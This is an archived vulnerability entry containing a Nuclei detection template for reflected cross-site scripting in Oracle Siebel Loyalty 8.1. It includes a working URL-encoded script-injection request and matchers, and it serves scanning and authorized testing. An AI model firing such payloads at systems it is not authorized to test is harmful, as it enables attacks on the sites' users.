---
title: 'oracle-siebel-xss: Oracle Siebel Loyalty 8.1 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: oracle
product: Oracle Siebel Loyalty
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-siebel-xss.yaml
biupoc_url: https://poc.biu.life/ti/buql1BZ11hUEnICfFt9bGPdwPuZYu2AtR_ufnUWo6igYRAD5TyxAm8TjjJJuOvGrM7lN6mKRy9BY1_luX65lFXcjH7vz_ONdY2zcWH99y3-6xF4
references:
- https://s4e.io/tools/oracle-siebel-loyalty-cross-site-scripting
- https://www.exploit-db.com/exploits/47762
- https://medium.com/@ben.waters/oracle-siebel-crm-persistent-cross-site-scripting-by-insecure-file-upload-dac2e3cc4a63
- https://www.tenable.com/plugins/nessus/212368
- https://dl.packetstormsecurity.net/1010-exploits/Oracle_Siebel_eBusiness_Application_Multiple_Cross_Site_Scripting.pdf
- https://www.uedbox.com/exploits/73936/
- https://www.securitylab.ru/vulnerability/391429.php
- https://xakep.ru/2010/03/02/51317/
- https://www.joesandbox.com/analysis/660853/0/html
- https://nvd.nist.gov/vuln/detail/CVE-2021-2368
---

# oracle-siebel-xss: Oracle Siebel Loyalty 8.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/buql1BZ11hUEnICfFt9bGPdwPuZYu2AtR_ufnUWo6igYRAD5TyxAm8TjjJJuOvGrM7lN6mKRy9BY1_luX65lFXcjH7vz_ONdY2zcWH99y3-6xF4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Oracle Siebel Loyalty
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Oracle Siebel Loyalty allows remote unauthenticated attackers to inject arbitrary Javascript code into the responses returned by the '/loyalty_enu/start.swe/' endpoint.

## PoC

```yaml
id: oracle-siebel-xss

info:
  name: Oracle Siebel Loyalty 8.1 - Cross-Site Scripting
  author: dhiyaneshDK
  severity: high
  description: A vulnerability in Oracle Siebel Loyalty allows remote unauthenticated attackers to inject arbitrary Javascript code into the responses returned by the '/loyalty_enu/start.swe/' endpoint.
  remediation: Upgrade to Siebel Loyalty version 8.2 or later.
  reference:
    - https://packetstormsecurity.com/files/86721/Oracle-Siebel-Loyalty-8.1-Cross-Site-Scripting.html
    - https://exploit-db.com/exploits/47762
    - https://docs.oracle.com/cd/E95904_01/books/Secur/siebel-security-hardening.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,oracle,siebel,packetstorm,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/loyalty_enu/start.swe/%3E%22%3E%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '</script><script>alert(document.domain)</script>'

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100e0dc1e62dbf69a52c0ac6f54b799fabfdbffe8e3c05fce0fc39f5890177c0a6902206fc5dc9bf6963180a92c8d10a85107e0756096f95c66f53f6c6092a69ceb9a24:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_oracle-siebel-xss-oracle-siebel-loyalty-8-1-cross-site-scripting.yaml`](../../pocs/2025/2025_oracle-siebel-xss-oracle-siebel-loyalty-8-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/oracle/oracle-siebel-xss.yaml
- https://s4e.io/tools/oracle-siebel-loyalty-cross-site-scripting
- https://www.exploit-db.com/exploits/47762
- https://medium.com/@ben.waters/oracle-siebel-crm-persistent-cross-site-scripting-by-insecure-file-upload-dac2e3cc4a63
- https://www.tenable.com/plugins/nessus/212368
- https://dl.packetstormsecurity.net/1010-exploits/Oracle_Siebel_eBusiness_Application_Multiple_Cross_Site_Scripting.pdf
- https://www.uedbox.com/exploits/73936/
- https://www.securitylab.ru/vulnerability/391429.php
- https://xakep.ru/2010/03/02/51317/
- https://www.joesandbox.com/analysis/660853/0/html
- https://nvd.nist.gov/vuln/detail/CVE-2021-2368
